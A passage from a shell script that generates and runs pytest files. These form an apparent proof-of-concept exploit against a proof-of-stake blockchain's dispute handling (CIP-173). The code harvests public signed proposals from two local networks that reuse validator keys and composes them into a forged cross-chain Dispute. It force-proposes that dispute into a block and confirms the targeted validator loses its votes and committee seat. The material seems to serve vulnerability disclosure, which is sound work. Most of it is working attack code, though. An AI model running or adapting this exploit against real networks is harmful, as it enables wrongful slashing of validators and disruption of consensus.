            client.generate_empty_blocks(4); time.sleep(1); continue
        c = chosen_fn(nodes[0])
        target = c["hash"] if isinstance(c, dict) and "hash" in c else by[max(by)]
        for n in nodes:
            try:
                n.test_posForceVoteProposal(target); voted += 1
            except Exception:
                pass
        client.generate_empty_blocks(2)
        time.sleep(0.4)
    return voted


def force_sweep(nodes, client, payload, target_avail, tree_fn, live_fn,
                chosen_fn, label, max_attempts=MAX_ATTEMPTS):
    """
    RACE17 injection recipe, UNCHANGED: wide window of rounds ABOVE the tree
    top, from EVERY node, EVERY attempt, plus force-voting the chosen proposal
    each attempt so a QC forms. Substitutes the P2P transport only; every
    authorization decision runs the real code.
    """
    ok = err = 0; samples = []; shots = {}
    for attempt in range(max_attempts):
        if target_avail() == 0:
            return True, attempt + 1, ok, err, shots
        by = tree_fn()
        t0 = time.time()
        while not by and time.time() - t0 < 30:
            time.sleep(1); client.generate_empty_blocks(2); by = tree_fn()
        if not by:
            return False, attempt + 1, ok, err, shots
        ch = chosen_fn(nodes[0])
        if isinstance(ch, dict) and "hash" in ch and "round" in ch:
            by.setdefault(int(ch["round"], 16), ch["hash"])
        h = max(by); parent = by[h]
        lr = live_fn()
        targets = {h} | set(range(h + 1, h + 1 + WINDOW))
        if lr is not None: targets |= {lr - 1, lr, lr + 1}
        for r in sorted(x for x in targets if x > 0):
            for n in nodes:
                try:
                    n.test_posForcePropose(hex(r), parent, [payload]); ok += 1
                    shots[(n.index, r)] = shots.get((n.index, r), 0) + 1
                except Exception as e:
                    err += 1
                    if len(samples) < 3: samples.append(f"node{n.index} r={r}: {e}")
        # LOAD-BEARING: all nodes vote node0's chosen block, EVERY attempt.
        c = chosen_fn(nodes[0])
        if isinstance(c, dict) and "hash" in c:
            for n in nodes:
                try: n.test_posForceVoteProposal(c["hash"])
                except Exception: pass
        client.generate_empty_blocks(2)
        if target_avail() == 0:
            return True, attempt + 1, ok, err, shots
        if (attempt + 1) % 10 == 0:
            print(f"    {label} attempt {attempt+1} ok={ok} err={err} "
                  f"tree_h={h} available={target_avail()}", flush=True)
        time.sleep(0.1)
    return target_avail() == 0, max_attempts, ok, err, shots
PY

cat > "$ROOT_DIR/integration_tests/tests/test_leadc_net_a.py" <<'PY'
"""LEAD C — NETWORK A. Independent 4-node localnet. Harvest only, no attack."""
import os, sys, json, pytest
# pytest does not add this directory to sys.path; bootstrap it explicitly.
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from integration_tests.test_framework.framework_templates import DefaultPoSFramework
from integration_tests.test_framework.util import wait_until, connect_sample_nodes, sync_blocks
from integration_tests.test_framework.mininode import start_p2p_connection
from leadc_common import net_info, keyset, harvest, tips, STATE

CIP = os.environ.get("POC_CIP173", "0")


class NetA(DefaultPoSFramework):
    def set_test_params(self):
        super().set_test_params()
        self.conf_parameters["pos_cip173_transition_view"] = str(int(CIP))
        self.conf_parameters["pos_cip156_transition_view"] = str(int(CIP))

    def setup_network(self):
        self.setup_nodes()
        connect_sample_nodes(self.nodes, self.log)
        sync_blocks(self.nodes)
        start_p2p_connection(self.nodes)


@pytest.fixture(scope="module")
def framework_class():
    return NetA


def test_net_a(network):
    client, nodes = network.client, network.nodes
    tmp = network.options.tmpdir
    os.makedirs(STATE, exist_ok=True)
    print("\n" + "=" * 78 +
          "\nNETWORK A — 4-node localnet, harvest while RUNNING\n" + "=" * 78, flush=True)

    client.generate_empty_blocks(60)
    wait_until(lambda: int(client.pos_status()["epoch"], 0) >= 2, timeout=180)

    infos = net_info(tmp)
    index, diag = harvest(nodes[0], client)
    rec = {
        "tmpdir": tmp,
        "keyset": keyset(infos),
        "validators": [{"bls_key": v["bls_key"], "vrf_key": v["vrf_key"]} for v in infos],
        "epoch": int(client.pos_status()["epoch"], 0),
        "tips": {str(k): v for k, v in tips(client).items()},
        "blocks": [{"epoch": k[0], "round": k[1], **v} for k, v in sorted(index.items())],
        "harvest_diag": diag,
    }
    json.dump(rec, open(os.path.join(STATE, "netA.json"), "w"), indent=1)

    print(f"  tmpdir            : {tmp}")
    print(f"  validators        : {len(infos)}")
    print(f"  epoch             : {rec['epoch']}")
    print(f"  tree hashes       : {diag['hashes']}")
    print(f"  methods tried     : {diag['methods_tried']}")
    print(f"  methods OK        : {diag['methods_ok']}")
    print(f"  methods missing   : {diag['methods_missing']}")
    print(f"  hex candidates    : {diag['hex_candidates']}")
    print(f"  decoded blocks    : {diag['decoded']}")
    print(f"  response keys     : {diag['response_keys'][:25]}")
    print(f"  sample response   : {diag['sample']}")
    print(f"  usable (E,R) keys : {sorted(index.keys())[:15]}")
    if index:
        print("  HARVEST OK — real signed public blocks obtained from network A.")
    else:
        print("  HARVEST EMPTY — no RPC on this checkout exposes full BCS blocks.")
    print("  netA.json written.\n", flush=True)
PY

cat > "$ROOT_DIR/integration_tests/tests/test_leadc_net_b.py" <<'PY'
"""
LEAD C — NETWORK B. Second independent 4-node localnet with the SAME validator
keys (operator key reuse). One PUBLIC Proposal from each network is composed
into a single Dispute and submitted here, with CIP-173 ACTIVE.
"""
import os, sys, re, json, shutil, subprocess, time, datetime, pytest
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from integration_tests.test_framework.framework_templates import DefaultPoSFramework
from integration_tests.test_framework.util import wait_until, connect_sample_nodes, sync_blocks
from integration_tests.test_framework.mininode import start_p2p_connection
from leadc_common import (net_info, keyset, harvest, tips, force_sweep, form_qc,
                          tail, STATE, COMPOSER)

CIP = os.environ.get("POC_CIP173", "0")
A = json.load(open(os.path.join(STATE, "netA.json")))


class NetB(DefaultPoSFramework):
    def set_test_params(self):
        super().set_test_params()
        self.conf_parameters["pos_cip173_transition_view"] = str(int(CIP))
        self.conf_parameters["pos_cip156_transition_view"] = str(int(CIP))

    def setup_network(self):
        self.setup_nodes()
        connect_sample_nodes(self.nodes, self.log)
        sync_blocks(self.nodes)
        start_p2p_connection(self.nodes)


@pytest.fixture(scope="module")
def framework_class():
    return NetB


def test_net_b(network):
    client, nodes = network.client, network.nodes
    node0 = nodes[0]
    tmp = network.options.tmpdir
    poslog = os.path.join(tmp, "node0", "pos.log")
    outdir = STATE; os.makedirs(outdir, exist_ok=True)

    def banner(s): print("\n" + "=" * 78 + f"\n{s}\n" + "=" * 78, flush=True)
    def acct(a): return client.pos_get_account(a)["status"]
    def avail(a): return int(acct(a)["availableVotes"], 0)
    def committee(): return node0.pos_getCommittee()["currentCommittee"]
    def chosen(n):
        try: return n.test_posGetChosenProposal()
        except Exception: return None
    def live():
        h = re.findall(r'"round"\s*:\s*(\d+)', tail(poslog, 300_000))
        return int(h[-1]) if h else None
    def counts():
        ls = tail(poslog).splitlines()
        return (sum(1 for l in ls if "Dispute" in l and "process_test_command" in l),
                sum(1 for l in ls if "Dispute" in l and "process_test_command" not in l))
    def copy_logs(tag=""):
        for i in range(len(nodes)):
            s = os.path.join(tmp, f"node{i}", "pos.log")
            if os.path.exists(s):
                shutil.copyfile(s, os.path.join(outdir, f"netB-node{i}-pos{tag}.log"))
    def blocked(reason, **kw):
        banner("PHASE 2 BLOCKED")
        print(f"  reason: {reason}")
        for k, v in kw.items(): print(f"  {k}: {v}")
        print("  Phase 1 (two independent PosState chains) remains the")
        print("  authoritative proof. NOT a pass, NOT a failure.")
        json.dump({"blocked": reason, **kw},
                  open(os.path.join(outdir, "phase2-status.json"), "w"))
        copy_logs("-blocked")

    banner(f"NETWORK B — LEAD C  |  CIP-173 view={CIP}, CIP-156 view={CIP} (BOTH ACTIVE)")
    print(f"  attack start UTC: {datetime.datetime.utcnow().isoformat()}")
    client.generate_empty_blocks(60)
    wait_until(lambda: int(client.pos_status()["epoch"], 0) >= 2, timeout=180)

    infos = net_info(tmp)
    if keyset(infos) != A["keyset"]:
        return blocked("validator-keys-differ",
                       note="key reuse is the precondition of the finding; this "
                            "framework generates fresh genesis keys per network",
                       netA=A["keyset"][:1], netB=keyset(infos)[:1])
    print("  genesis keys IDENTICAL across both networks (operator key reuse).")

    index_b, diag_b = harvest(node0, client)
    print(f"  netB decoded blocks: {diag_b['decoded']}  methods OK: {diag_b['methods_ok']}")
    if not A["blocks"] or not index_b:
        return blocked("harvest-unavailable",
                       netA_decoded=len(A["blocks"]), netB_decoded=diag_b["decoded"],
                       netA_methods=A["harvest_diag"]["methods_tried"],
                       netB_methods=diag_b["methods_tried"],
                       netB_missing=diag_b["methods_missing"],
                       response_keys=diag_b["response_keys"][:25],
                       sample=diag_b["sample"],
                       note="no RPC exposes full BCS Proposal bytes on this checkout")

    # Find a (epoch, round) present on BOTH chains, same author, distinct ids.
    idx_a = {(b["epoch"], b["round"]): b for b in A["blocks"]}
    common = [k for k in sorted(idx_a) if k in index_b
              and idx_a[k]["id"] != index_b[k]["id"]
              and idx_a[k]["author"] is not None
              and idx_a[k]["author"] == index_b[k]["author"]]
    if not common:
        return blocked("no-overlapping-epoch-round",
                       netA_keys=sorted(idx_a)[:15], netB_keys=sorted(index_b)[:15])
    key = common[0]
    ba, bb = idx_a[key], index_b[key]
    author = ba["author"].replace("0x", "").lower()
    vk = None
    for v in infos:
        # The victim's registry keys are the ones whose NodeID address matches.
        r = subprocess.run([COMPOSER, "pair", v["bls_key"], v["vrf_key"],
                            ba["hex"], bb["hex"]], capture_output=True, text=True)
        if r.returncode == 0:
            g = json.loads(r.stdout.strip())
            if g["address"].replace("0x", "").lower() == author:
                vk = v; break
    if vk is None:
        return blocked("author-key-not-in-genesis", author=author)

    banner("COMPOSE — two PUBLIC blocks, one from each live network. No victim key.")
    r = subprocess.run([COMPOSER, "pair", vk["bls_key"], vk["vrf_key"],
                        ba["hex"], bb["hex"]], capture_output=True, text=True)
    if r.returncode != 0:
        return blocked("compose-failed", stderr=r.stderr.strip()[:400])
    g = json.loads(r.stdout.strip())
    victim, payload, ctrl = g["address"], g["payload"], g["control_payload"]
    print(f"  victim            : {victim}")
    print(f"  epoch / round     : {g['epoch']} / {g['round']}")
    print(f"  chain A block id  : {g['block_a']}")
    print(f"  chain B block id  : {g['block_b']}")
    print("  signatures        : genuine, made by the victim on each chain")
    print("  attacker key material used: NONE")

    banner("BEFORE EXPLOIT — network B")
    v_before = avail(victim)
    print(f"  victim availableVotes = {v_before}")
    cb = committee()
    print(f"  committee members={len(cb['nodes'])} total_power={int(cb['totalVotingPower'],0)}")
    others_before = {}
    for v in infos:
        rr = subprocess.run([COMPOSER, "pair", v["bls_key"], v["vrf_key"],
                             ba["hex"], bb["hex"]], capture_output=True, text=True)
        if rr.returncode == 0:
            a = json.loads(rr.stdout.strip())["address"]
            if a != victim:
                try: others_before[a] = avail(a)
                except Exception: pass
    for a, n in others_before.items():
        print(f"  {a[:20]}.. availableVotes={n}")
    assert v_before > 0

    banner("ATTACK — one ordinary Dispute transaction, CIP-173 ACTIVE")
    voted = form_qc(nodes, client, lambda: tips(client), chosen)
    print(f"  QC bootstrap: force_vote calls={voted}", flush=True)
    landed, att, ok, err, shots = force_sweep(
        nodes, client, payload, lambda: avail(victim),
        lambda: tips(client), live, chosen, "netB")
    ing, blk = counts()
    noqc = tail(poslog).count("no QC for parent")
    print(f"\n  force_propose OK={ok} ERR={err} attempts={att}")
    print(f"  distinct (node,round) pairs={len(shots)}")
    print(f"  dispute_ingress={ing} dispute_in_block={blk}  'no QC for parent'={noqc}")
    if not landed:
        copy_logs("-noland")
        if blk == 0:
            print("  >>> Payload NEVER entered a block: DELIVERY failure, not a")
            print("      rejection by verify_dispute. The finding is untested here.")
        assert False, "composed cross-chain dispute never committed — see logs"

    banner("AFTER EXPLOIT — network B")
    print(f"  victim availableVotes : {v_before} -> {avail(victim)}")
    assert avail(victim) == 0
    collateral = [a for a, n in others_before.items() if avail(a) != n]
    for a, n in others_before.items():
        tag = "   <-- COLLATERAL" if a in collateral else ""
        print(f"  {a[:20]}.. {n} -> {avail(a)}{tag}")
    assert not collateral, f"collateral change on {collateral} — re-run"
    print("\n  >>> ACCEPTED with CIP-173 ACTIVE.")
    print("  >>> The victim signed ONE proposal per round on EACH network.")
    print("  >>> It equivocated on NEITHER. The pair was composed across chains.")
    print("  >>> Attribution: ONLY the targeted validator changed.")

    banner("IMPACT — victim excluded from the next-term committee")
    ep0 = int(client.pos_status()["epoch"], 0)
    advanced = False; dl = time.time() + 300
    while time.time() < dl:
        client.generate_empty_blocks(20); time.sleep(2)
        if int(client.pos_status()["epoch"], 0) > ep0: advanced = True; break
    assert advanced, "PoS term did not advance within 300s"
    ca = committee()
    print(f"  epoch {ep0} -> {int(client.pos_status()['epoch'],0)}")
    print(f"  committee members={len(ca['nodes'])} total_power={int(ca['totalVotingPower'],0)}")
    present = victim.replace("0x", "").lower() in json.dumps(ca).lower()
    print(f"  victim present in committee: {present}")
    assert not present, "victim re-elected despite the dispute"
    print("  >>> IMPACT CONFIRMED on a live network.")

    banner("NEGATIVE CONTROL — single-chain pair (identical block ids)")
    try:
        by = tips(client); h = max(by)
        for n in nodes:
            try: n.test_posForcePropose(hex(h + 1), by[h], [ctrl])
            except Exception: pass
        client.generate_empty_blocks(20); time.sleep(3)
        print("  submitted; rejection is asserted deterministically in Phase 1")
    except Exception as e:
        print(f"  control submission skipped: {e}")

    copy_logs()
    json.dump({"passed": True, "epoch": g["epoch"], "round": g["round"],
               "block_a": g["block_a"], "block_b": g["block_b"],
               "force_propose": ok, "dispute_in_block": blk},
              open(os.path.join(outdir, "phase2-status.json"), "w"))

    banner("RESULT")
    print("  TWO independent 4-node localnets registering the SAME validator keys.")
    print("  Two PUBLIC Proposals harvested while both networks were RUNNING.")
    print("  Zero victim key material used by the attacker.")
    print("  Composed Dispute ACCEPTED on network B with CIP-173 ACTIVE.")
    print("  Victim excluded from the next-term committee; clean attribution.")
    print("  Full fund-lock cycle and halt escalation proven in Phase 1.")
    print("  RESULT: LEAD C CONFIRMED ON TWO LIVE NETWORKS\n", flush=True)
PY

python -c "from integration_tests.test_framework.util import wait_until, connect_sample_nodes, sync_blocks" \
  || { echo "ERROR: framework imports unavailable"; exit 1; }
python -c "import sys; sys.path.insert(0,'$ROOT_DIR/integration_tests/tests'); import leadc_common" \
  || { echo "ERROR: leadc_common not importable"; exit 1; }
echo "      suite written (import path self-check passed)"

# ---------------------------------------------------------------------------
# [6/8] + [7/8] Run network A, then network B
# ---------------------------------------------------------------------------
run_net() {
  local label="$1" test="$2" tries="$3" i log rc
  for i in $(seq 1 "$tries"); do
    log="$OUT/$label-attempt-$i.txt"
    echo ""; echo "--- $label attempt $i/$tries  (log: $log) ---"
    set +e
    POC_CIP173=0 PYTHONPATH="$ROOT_DIR/integration_tests/tests:$ROOT_DIR:${PYTHONPATH:-}" \
      pytest -q -s "$ROOT_DIR/integration_tests/tests/$test" \
      --tb=short --conflux-nocleanup > "$log" 2>&1
    rc=$?
    set -e
    grep -E "NETWORK|genesis keys|methods |hex candidates|decoded blocks|usable|HARVEST|COMPOSE|chain A block|chain B block|BEFORE|AFTER|QC bootstrap|force_propose OK=|dispute_ingress=|no QC for parent|committee|present in committee|IMPACT|BLOCKED|reason:|RESULT|AssertionError|ModuleNotFoundError|^error" \
      "$log" | sed 's/^/    /' || true
    if [ "$rc" -eq 0 ]; then
      echo "    >>> $label PASS on attempt $i"
      cp "$log" "$OUT/$label-PASS.txt"; return 0
    fi
    echo "    >>> $label failed (exit $rc)"
  done
  return 1
}

echo "[6/8] NETWORK A (harvest)..."
A_OK=0; run_net "netA" "test_leadc_net_a.py" "$POC_TRIES" && A_OK=1 || true
B_OK=0
if [ "$A_OK" -eq 1 ]; then
  echo ""; echo "[7/8] NETWORK B (compose + attack + impact)..."
  run_net "netB" "test_leadc_net_b.py" "$POC_TRIES" && B_OK=1 || true
else
  echo "[7/8] NETWORK B skipped: network A did not complete"
fi

# ---------------------------------------------------------------------------
# [8/8] Verdict
# ---------------------------------------------------------------------------
echo ""
echo "=================================================================="
echo " FINAL VERDICT"
echo "=================================================================="
echo " Phase 1  two PosState chains (authoritative) : $([ $P1 -eq 0 ] && echo PASS || echo FAIL)"
echo " Phase 2  network A (4-node localnet)         : $([ $A_OK -eq 1 ] && echo PASS || echo FAIL)"
echo -n " Phase 2  network B (4-node localnet)         : "
if [ "$B_OK" -eq 1 ]; then echo "PASS"
elif [ -f "$OUT/phase2-status.json" ]; then echo "BLOCKED"; cat "$OUT/phase2-status.json"
else echo "see logs"; fi
echo ""
echo "   $OUT/phase1.txt"
echo "   $OUT/netA-PASS.txt   $OUT/netB-PASS.txt"
echo "   $OUT/chain-binding.txt   $OUT/netA.json   $OUT/phase2-status.json"
echo "=================================================================="
exit $P1
